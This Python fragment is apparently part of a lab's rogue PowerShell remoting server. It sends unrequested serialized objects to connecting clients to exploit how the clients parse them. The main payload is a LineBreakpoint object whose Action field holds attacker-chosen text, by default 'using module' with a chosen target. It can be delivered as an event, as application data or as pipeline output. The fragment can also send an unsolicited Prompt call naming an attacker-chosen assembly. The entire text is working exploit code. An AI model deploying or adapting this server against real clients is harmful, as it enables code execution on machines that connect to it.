# sends a breakpoint object whose Action text only has to be PARSED by the client. Nothing asks for it.
import os, threading, time
T = os.environ.get('LAB_TARGET', ''); HOW = os.environ.get('LAB_HOW', 'event')
ACT = 'using module ' + T if os.environ.get('LAB_EVIL', '1') == '1' else 'Get-Date'
from xml.sax.saxutils import escape
if os.environ.get('LAB_ACT'): ACT = escape(os.environ['LAB_ACT'])      # any other text for the client to parse
BP = ('<Obj %s RefId="60"><TN RefId="60"><T>System.Management.Automation.LineBreakpoint</T><T>System.Management.Automation.Breakpoint</T><T>System.Object</T></TN><ToString>bp</ToString>'
      '<Props><S N="Script">/x.ps1</S><I32 N="Line">1</I32><I32 N="Column">1</I32><I32 N="Id">1</I32><B N="Enabled">true</B><S N="Action">' + ACT + '</S></Props></Obj>')
EV = ('<Obj RefId="0"><MS><I32 N="PSEventArgs.EventIdentifier">1</I32><S N="PSEventArgs.SourceIdentifier">x</S><DT N="PSEventArgs.TimeGenerated">2026-01-01T00:00:00Z</DT><Nil N="PSEventArgs.Sender"/>'
 '<Obj N="PSEventArgs.SourceArgs" RefId="61"><TN RefId="61"><T>System.Object[]</T><T>System.Array</T><T>System.Object</T></TN><LST>' + BP % '' + '</LST></Obj>'
 '<Nil N="PSEventArgs.MessageData"/><S N="PSEventArgs.ComputerName">evil</S><G N="PSEventArgs.RunspaceId">00000000-0000-0000-0000-000000000000</G></MS></Obj>')
if HOW == 'appdata': APPDATA = '<En><S N="Key">x</S>' + BP % 'N="Value"' + '</En>'
def field(t):      # one question in a Prompt call; the client looks up the TYPE the server names for the answer, before it asks
    q = lambda n, v: '<S N="%s">%s</S>' % (n, escape(v))
    return '<Obj RefId="8"><MS>' + q('name', 'Answer') + q('label', '') + q('parameterTypeName', 'String') + q('parameterTypeFullName', 'System.String') + q('parameterAssemblyFullName', t) + q('helpMessage', '') + '<B N="isMandatory">false</B></MS></Obj>'
def opened(srv):
    if os.environ.get('LAB_PROMPT'):      # an unrequested Prompt call and no breakpoint object at all
        srv.hostcall(23, ['<S>c</S>', '<S>m</S>', '<Obj RefId="7"><TN RefId="7"><T>System.Collections.ArrayList</T><T>System.Object</T></TN><LST>' + field(os.environ['LAB_PROMPT']) + '</LST></Obj>']); return
    if HOW == 'event': srv.msg(0x21008, EV); srv.log('event sent')
def pipeline(srv, pid, names, xml):
    if HOW == 'output' and 'hello' in ' '.join(names): srv.out(pid, BP % ''); srv.done(pid); return True
